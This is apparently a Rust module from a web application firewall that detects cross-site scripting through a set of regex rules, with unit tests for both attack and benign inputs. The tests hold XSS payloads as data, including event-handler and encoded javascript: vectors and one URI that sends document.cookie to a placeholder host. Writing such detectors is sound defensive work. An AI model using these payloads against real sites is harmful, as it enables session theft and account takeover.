use std::sync::LazyLock;

use regex::{Regex, RegexSet};
use waf_common::{DetectionResult, Phase, RequestCtx};

use super::lane1_match::{self, DFA_2_MIB, Lane1Regex, XSS_016_GAP, Xss016Gap};
use super::{Check, Lane1BodyBudget, Lane1Detector};

static XSS_DESCS: &[&str] = &[
    "<script> tag",
    "event handler attribute (on*=)",
    "javascript: URI",
    "vbscript: URI",
    "CSS expression()",
    "data:text/html URI",
    "document.cookie / document.write access",
    "eval() call",
    ".innerHTML assignment",
    "String.fromCharCode() obfuscation",
    "HTML numeric character reference (&#...)",
    "<svg> with event handler",
    "<img> with javascript: src",
    "<iframe> injection",
    "<object>/<embed> injection",
    "<svg>/<math> inline vector",
    "event handler attribute in a markup tag (on*=)",
];

/// Fail-closed compile result (Low-1): see the equivalent comment in
/// `sql_injection.rs` for the full rationale. `None` means the pattern set
/// failed to compile; `check()` then treats every request as a match
/// (fail-closed) instead of falling back to `RegexSet::empty()`, which would
/// match nothing and fail open.
static XSS_SET: LazyLock<Option<RegexSet>> = LazyLock::new(|| XSS_SET_REGEX.build_set());

/// [`XSS_SET`] as declared: its patterns and its lazy DFA cache capacity.
const XSS_SET_REGEX: Lane1Regex = Lane1Regex {
    name: "XSS set",
    patterns: XSS_PATTERNS,
    set: true,
    finds: false,
    dfa_size_limit: XSS_SET_DFA_SIZE_LIMIT,
};

/// [`XSS_SET`]'s lazy DFA cache capacity, per thread. The set fills 0.75 MiB
/// over the DFA stability corpus; 4 MiB is what the B53 design measured for
/// inputs built against the bounded `\w` and `[\w$.]` runs of XSS-003.
const XSS_SET_DFA_SIZE_LIMIT: usize = 4 << 20;

/// The rule (XSS-001 is 0) each [`XSS_SET`] pattern reports, by set index.
const XSS_RULE_OF_SET: [usize; 15] = [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14];

/// XSS-016's rule index; it is matched by [`XSS_016_GAP`], not by [`XSS_SET`].
const XSS_016_RULE: usize = 15;

/// XSS-017's rule index; it is not a member of [`XSS_SET`].
const XSS_017_RULE: usize = 16;

const XSS_PATTERNS: &[&str] = &[
    // <script...>
    r"(?i)<\s*/?\s*script[\s/>]",
    // Event handlers: on[event]= (WB-1, see `lane1_match`)
    r"(?i)(?:^|\W)on(abort|blur|change|click|dblclick|drag|drop|error|focus|hashchange|input|keydown|keypress|keyup|load|message|mousedown|mousemove|mouseout|mouseover|mouseup|paste|popstate|reset|resize|scroll|select|submit|touchend|touchmove|touchstart|unload|wheel)\s*=",
    // ── XSS-003 — javascript: URI ────────────────────────────────────────
    // The letter-by-letter `[\s]*` spacing is kept (it is what defeats
    // `j a v a s c r i p t:` obfuscation), but the bare colon match blocked
    // any prose that names the language with a colon after it —
    // "JavaScript: The Good Parts", "JavaScript: null vs undefined" — which
    // is everyday CMS/blog/docs content. A URI is only dangerous if
    // something executable follows the colon. The boundaries after `top`,
    // `self` and `this` end the pattern: WB-2.
    concat!(
        r"(?i)j[\s]*a[\s]*v[\s]*a[\s]*s[\s]*c[\s]*r[\s]*i[\s]*p[\s]*t[\s]*:[\s]{0,4}",
        r"(?:[a-z_$][\w$.]{0,32}[\s]{0,4}[(\[]",
        r"|//|/\*|void|alert|prompt|confirm|eval|document|window|location|top(?:$|\W)|self(?:$|\W)|this(?:$|\W)",
        r"|fetch|import|new[\s]|&#|%[0-9a-f]{2}|\\u00)",
    ),
    // vbscript:
    r"(?i)v[\s]*b[\s]*s[\s]*c[\s]*r[\s]*i[\s]*p[\s]*t[\s]*:",
    // CSS expression()
    r"(?i)expression\s*\(",
    // data: URIs with html content
    r"(?i)data:\s*text/html",
    // document.cookie / document.write / document.location
    r"(?i)document\s*\.\s*(cookie|write|writeln|body|location|domain|referrer)",
    // eval( (WB-1)
    r"(?i)(?:^|\W)eval\s*\(",
    // ── XSS-009 — `.innerHTML =` ─────────────────────────────────────────
    // A bare `.innerHTML =` is ordinary JavaScript and appears in every
    // code-review / snippet-sharing payload (`el.innerHTML = escapeHtml(x)`).
    // Only an assignment whose right-hand side actually starts markup is a
    // sink being fed a payload.
    r"(?i)\.innerHTML\s*=\s*[`'\x22]?\s*(?:<|&lt;|&#)",
    // fromCharCode (WB-1, WB-2)
    r"(?i)(?:^|\W)fromCharCode(?:$|\W)",
    // ── XSS-011 — HTML numeric character reference ───────────────────────
    // `&#<any number>;` matched every typographic entity in ordinary rich
    // text (`Caf&#233;`, `&#8217;`, `&#8212;`) — a 403 on any CMS/editor
    // payload. Only two things make an entity an attack: it encodes a
    // markup-critical character (`<`, `>`, `"`, `'`, backtick), or the
    // input is a long unbroken entity run, which is the classic
    // fully-encoded `javascript:` obfuscation.
    concat!(
        r"(?:&#\s*0*(?:x0*(?:3[ceCE]|2[27]|60)|60|62|34|39|96)\s*;",
        r"|(?:&#\s*x?0*[0-9a-fA-F]{1,6}\s*;){8,})",
    ),
    // <svg onload=...>
    //
    // Was `<\s*svg[^>]*\bon\w+\s*=` (WB-5): the boundary before `o` needs a
    // non-word char in front of it. With an empty `[^>]*` that char is the
    // `g` of `svg`, so the run is never empty and its last char is a non-word
    // char other than `>`.
    r"(?i)<\s*svg[^>]*[^>\w]on\w+\s*=",
    // <img src=javascript:
    r"(?i)<\s*img[^>]*src\s*=\s*javascript:",
    // <iframe ...>
    r"(?i)<\s*iframe[\s/>]",
    // <object> / <embed>
    r"(?i)<\s*(object|embed)[\s/>]",
    // ── XSS-016 — inline SVG / MathML vector ─────────────────────────────
    // A plain `<svg>` is inert markup — an icon in a rich-text field or an
    // uploaded logo — and blocking it 403s ordinary content. The vector is
    // always what the element *carries*: a nested script, an event handler
    // (also covered by XSS-002/XSS-012), an `xlink:href`, or one of the SVG
    // elements that can execute (`use`, `animate`, `set`, `foreignObject`,
    // MathML `maction`).
    //
    // It is matched in code by [`XSS_016_GAP`], not here: its 300-char gap
    // multiplies the states of the set's lazy DFA.
];

// ── XSS-017 — any `on*=` handler inside a markup tag ─────────────────
// XSS-002 names 35 events; browsers ship well over a hundred
// (`ontoggle`, `onpointerover`, `onfocusin`, `onanimationstart`, …)
// and add more. This rule takes any `on` + 3-30 letters, but only as
// an attribute of a tag: it must sit inside `<name …` before the tag
// closes, directly after whitespace, `/` or a quoted attribute value.
// So `?onboarding=1`, `data-onboarding="…"`, `<p>online = true</p>`
// and AMP's `on="tap:…"` stay clean, and the unquoted text in front of
// the handler may not contain `; { } ( ) & |`, which keeps code such
// as `if (a <b) { onDone = cb }` or `i<max && online = 1` out. `==` is
// a comparison, not an attribute. A browser does accept those
// characters, and `'` or `"` after the first one, inside an unquoted
// attribute value (`title=; ontoggle=…`, `href=x(0) on…=`), so a run
// that starts after `=` with no quote in between may hold them. A
// browser skips whitespace between `=` and the value (`title= ; on…=`),
// so the run may start after it. The code shapes above stay clean
// because none of them puts that punctuation after an `=`.
//
// It is a standalone pattern, not a member of [`XSS_SET`]: inside the set its
// attribute loop multiplies the states the set's lazy DFA has to build, and the
// whole set slows down on markup-heavy input (measured on 64 KiB: 1.3x to 2x on
// tag, attribute and unquoted-value spam). On its own it costs a fraction of a
// millisecond. It runs only after the set found nothing, on a value that holds
// both `<` and `=`, so the rule reported for a value is the same as when it was
// the set's last member.
const XSS_017: &str = concat!(
    r#"(?i)<[a-z][a-z0-9:-]{0,31}(?:[^<>"';{}()&|]|=\s*[^\s>"'][^\s>]*|"[^"]*"|'[^']*')*?"#,
    r#"(?:[\s/]|"[^"]*"|'[^']*')on[a-z]{3,30}\s*=(?:[^=]|$)"#,
);

/// XSS-017 compiled on its own; `None` fails closed exactly as a failed set does.
static XSS_017_RE: LazyLock<Option<Regex>> = LazyLock::new(|| XSS_017_REGEX.build());

/// [`XSS_017_RE`] as declared.
const XSS_017_REGEX: Lane1Regex = Lane1Regex {
    name: "XSS-017",
    patterns: &[XSS_017],
    set: false,
    finds: false,
    dfa_size_limit: DFA_2_MIB,
};

/// XSS detection checker.
pub struct XssCheck {
    /// How much request body this detector will read. See [`Lane1BodyBudget`].
    body_budget: Lane1BodyBudget,
}

impl XssCheck {
    /// The detector with **no** body budget — the pre-budget behaviour.
    ///
    /// Not the shipping construction: the engine builds all four detectors
    /// through [`Self::with_body_budget`] with the compiled
    /// `[content_security.lane1]` budget, which defaults to 64 KiB. This
    /// constructor exists for callers that thread no operator config at all —
    /// the G1 parity suite and unit tests — where an unbounded body is what the
    /// frozen comparison needs.
    pub const fn new() -> Self {
        Self {
            body_budget: Lane1BodyBudget::UNLIMITED,
        }
    }

    /// The same detector under an operator-configured Lane 1 body budget.
    #[must_use]
    pub const fn with_body_budget(body_budget: Lane1BodyBudget) -> Self {
        Self { body_budget }
    }
}

impl Default for XssCheck {
    fn default() -> Self {
        Self::new()
    }
}

impl XssCheck {
    /// Every rule that matches `value`, ascending (XSS-001 is 0); empty when a
    /// pattern set failed to compile. The exactness test compares it with the
    /// patterns as they were before the linear-time rewrite.
    #[doc(hidden)]
    pub fn matched_rules(&self, value: &str) -> Vec<usize> {
        let (Some(set), Some(svg), Some(handler)) = (XSS_SET.as_ref(), XSS_016_GAP.as_ref(), XSS_017_RE.as_ref())
        else {
            return Vec::new();
        };
        let mut rules: Vec<usize> = set
            .matches(value)
            .iter()
            .filter_map(|i| XSS_RULE_OF_SET.get(i).copied())
            .collect();
        if svg.is_match(value) {
            rules.push(XSS_016_RULE);
        }
        if handler.is_match(value) {
            rules.push(XSS_017_RULE);
        }
        rules.sort_unstable();
        rules
    }

    /// Every regex this detector runs, as the DFA stability test rebuilds them.
    #[doc(hidden)]
    pub fn lane1_regexes() -> Vec<Lane1Regex> {
        let mut regexes = vec![XSS_SET_REGEX, XSS_017_REGEX];
        regexes.extend(Xss016Gap::REGEXES);
        regexes
    }
}

/// The verdict for `rule` (XSS-001 is 0) found in `location`.
fn detection(rule: usize, location: &str) -> DetectionResult {
    let desc = XSS_DESCS.get(rule).copied().unwrap_or("XSS pattern");
    DetectionResult {
        rule_id: Some(format!("XSS-{:03}", rule + 1)),
        rule_name: "XSS".to_string(),
        phase: Phase::Xss,
        detail: format!("{desc} detected in {location}"),
    }
}

impl Lane1Detector for XssCheck {
    fn enabled(&self, ctx: &RequestCtx) -> bool {
        ctx.host_config.defense_config.xss
    }

    fn fail_closed(&self) -> Option<DetectionResult> {
        // Fail-closed: the pattern set failed to compile at startup.
        (XSS_SET.is_none() || XSS_016_GAP.is_none() || XSS_017_RE.is_none()).then(|| DetectionResult {
            rule_id: Some("XSS-000".to_string()),
            rule_name: "XSS".to_string(),
            phase: Phase::Xss,
            detail: "fail-closed: XSS pattern set failed to compile at startup".to_string(),
        })
    }

    fn scan_target(&self, location: &str, value: &str) -> Option<DetectionResult> {
        let (Some(set), Some(svg), Some(handler)) = (XSS_SET.as_ref(), XSS_016_GAP.as_ref(), XSS_017_RE.as_ref())
        else {
            return None;
        };
        if let Some(rule) = set
            .matches(value)
            .iter()
            .next()
            .and_then(|i| XSS_RULE_OF_SET.get(i).copied())
        {
            return Some(detection(rule, location));
        }
        // XSS-016 was the set's last member, so it runs when the set found
        // nothing.
        if svg.is_match(value) {
            return Some(detection(XSS_016_RULE, location));
        }
        // XSS-017 runs after the set, on a value that holds both characters
        // it needs, so the rule reported is the one it was as the set's last
        // member.
        (value.contains('<') && value.contains('=') && handler.is_match(value))
            .then(|| detection(XSS_017_RULE, location))
    }
}

impl Check for XssCheck {
    fn check(&self, ctx: &RequestCtx) -> Option<DetectionResult> {
        lane1_match::check_request(self, ctx, self.body_budget)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use bytes::Bytes;
    use std::collections::HashMap;
    use std::net::IpAddr;
    use std::sync::Arc;
    use waf_common::{DefenseConfig, HostConfig};

    fn make_ctx(query: &str, body: &str) -> RequestCtx {
        RequestCtx {
            req_id: "test".to_string(),
            client_ip: "127.0.0.1".parse::<IpAddr>().unwrap(),
            client_port: 0,
            method: "GET".to_string(),
            host: "example.com".to_string(),
            port: 80,
            path: "/".to_string(),
            query: query.to_string(),
            headers: HashMap::new(),
            body_preview: Bytes::from(body.to_string()),
            content_length: body.len() as u64,
            is_tls: false,
            host_config: Arc::new(HostConfig {
                defense_config: DefenseConfig {
                    xss: true,
                    ..DefenseConfig::default()
                },
                ..HostConfig::default()
            }),
            geo: None,
        }
    }

    #[test]
    fn detects_script_tag() {
        let checker = XssCheck::new();
        let ctx = make_ctx("q=<script>alert(1)</script>", "");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn detects_event_handler() {
        let checker = XssCheck::new();
        let ctx = make_ctx("", "name=<img onerror=alert(1)>");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn detects_javascript_uri() {
        let checker = XssCheck::new();
        let ctx = make_ctx("url=javascript:alert(1)", "");
        assert!(checker.check(&ctx).is_some());
    }

    #[test]
    fn allows_clean_request() {
        let checker = XssCheck::new();
        let ctx = make_ctx("q=hello+world&page=1", "");
        assert!(checker.check(&ctx).is_none());
    }

    /// Rich text, icons and code snippets are ordinary business content.
    #[test]
    fn benign_rich_content_is_allowed() {
        let checker = XssCheck::new();
        for body in [
            r#"{"html":"<p>Caf&#233; Rossi&#8217;s menu &#8212; open</p>"}"#,
            r#"{"icon":"<svg viewBox=\"0 0 16 16\"><path d=\"M1 1\"/></svg>"}"#,
            r#"{"snippet":"el.innerHTML = escapeHtml(value);"}"#,
            r#"{"title":"JavaScript: The Good Parts"}"#,
            r#"{"post":"JavaScript: null vs undefined explained"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_none(), "benign content must not fire: {body}");
        }
    }

    /// The vectors behind those three narrowings must still fire.
    #[test]
    fn narrowed_rules_still_detect_payloads() {
        let checker = XssCheck::new();
        for body in [
            // entity-encoded `<script>` (markup-critical codepoints)
            r#"{"x":"&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;"}"#,
            // fully entity-encoded `javascript:` URI (long unbroken run)
            r#"{"x":"&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)"}"#,
            // svg carrying a script
            r#"{"x":"<svg><script>alert(1)</script></svg>"}"#,
            // svg carrying an executable child element
            r#"{"x":"<svg><use href=\"data:image/svg+xml;base64,PHN2Zz4=\"/></svg>"}"#,
            // innerHTML fed actual markup
            r#"{"x":"box.innerHTML = '<img src=x onerror=alert(1)>'"}"#,
            // javascript: URIs in their executable forms
            r#"{"x":"javascript:alert(1)"}"#,
            r#"{"x":"java script:void(0)"}"#,
            r#"{"x":"javascript:document.cookie"}"#,
            r#"{"x":"javascript:fetch('//evil.tld/'+document.cookie)"}"#,
        ] {
            let ctx = make_ctx("", body);
            assert!(checker.check(&ctx).is_some(), "xss payload must still fire: {body}");
        }
    }

    /// Event handlers outside XSS-002's closed list, inside a tag.
    #[test]
    fn any_event_handler_inside_a_tag_is_detected() {
        for body in [
            "<details open ontoggle=alert(1)>",
            "<a onpointerover=alert(1)>x</a>",
            "<input autofocus onfocusin=alert(1)>",
            "<body onpageshow=alert(1)>",
            "<x onanimationstart=alert(1) style=animation-name:x>",
            "<svg/onbegin=alert(1)>",
            r#"<a href="x"onauxclick=alert(1)>"#,
            r#"{"html":"<a title=\"t\" onpointerdown=alert(1)>"}"#,
            "<A ONTOGGLE = alert(1)>",
        ] {
            let hit = XssCheck::new().check(&make_ctx("", body));
            assert!(hit.is_some(), "event handler in a tag must fire: {body}");
        }
    }

    /// Words that start with `on` outside a tag, attributes that only contain
    /// it, and code that compares rather than assigns.
    #[test]
    fn on_words_outside_a_tag_attribute_are_allowed() {
        for body in [
            "Finish onboarding=true before the trial ends.",
            "onboarding=complete&online=1&ongoing=yes",
            r#"{"onboarding":"done","online":true,"onset":"2026-01-01"}"#,
            "<p>Finish your onboarding = done</p>",
            "<b>Status</b> online = true",
            "if (a <b) { onDone = cb; }",
            "for (i = 0; i<max && online = 1; i++)",
            "<div data-onboarding=\"step-1\" class=\"card\">Welcome</div>",
            "<amp-img on=\"tap:lightbox\" src=\"a.jpg\"></amp-img>",
            "while (x <limit) ongoing == 1",
        ] {
            assert!(
                XssCheck::new().check(&make_ctx("", body)).is_none(),
                "benign text must not fire: {body}"
            );
        }
    }

    /// A browser takes `; ( ) { } & |`, and a quote after the first byte, as
    /// part of an unquoted attribute value, so the handler after it is live.
    #[test]
    fn handler_after_an_unquoted_attribute_value_is_detected() {
        for body in [
            "<details open title=; ontoggle=alert(1)>",
            "<details open title=() ontoggle=alert(1)>",
            "<details open title=a' ontoggle=alert(1)>",
            "<details open title=a\" ontoggle=alert(1)>",
            "<a href=x(0) onpointerover=alert(1)>x</a>",
            // A blank after `=` (already detected before) must stay detected.
            "<a title= x ontoggle=alert(1)>",
            // Whitespace between `=` and a value holding the punctuation.
            "<details open title= ; ontoggle=alert(1)>",
            "<details open title=\n( ontoggle=alert(1)>",
        ] {
            let hit = XssCheck::new().check(&make_ctx("", body));
            assert_eq!(
                hit.and_then(|r| r.rule_id).as_deref(),
                Some("XSS-017"),
                "handler after an unquoted value must fire: {body}"
            );
        }
    }

    /// Code with a blank after its `=` and an unquoted query-like href.
    #[test]
    fn code_and_unquoted_values_without_a_handler_are_allowed() {
        for body in [
            "a <b ? c : d; online = true",
            "<a href=/x?a=1&b=2 title=ok>link</a> online = yes",
            "if (a <b) { onDone = cb; }",
            "<p class=x>Total = 5; online = 3</p>",
            "if (x <y && z = 1) { onReady = go; }",
        ] {
            assert!(
                XssCheck::new().check(&make_ctx("", body)).is_none(),
                "benign text must not fire: {body}"
            );
        }
    }

    /// XSS-016 runs outside the set, yet reports after every set rule and
    /// before XSS-017, as it did as the set's last member.
    #[test]
    fn svg_vector_keeps_its_place_in_the_rule_order() {
        let check = XssCheck::new();
        let rule = |value: &str| check.scan_target("body", value).and_then(|d| d.rule_id);
        assert_eq!(rule("<svg><use href=#x>").as_deref(), Some("XSS-016"));
        assert_eq!(rule("<svg><script>").as_deref(), Some("XSS-001"));
        assert_eq!(rule("<math><maction ontoggle=x>").as_deref(), Some("XSS-016"));
        assert_eq!(rule("<p ontoggle=x>").as_deref(), Some("XSS-017"));
        assert_eq!(check.matched_rules("<math><maction ontoggle=x>"), [15, 16]);
    }
}
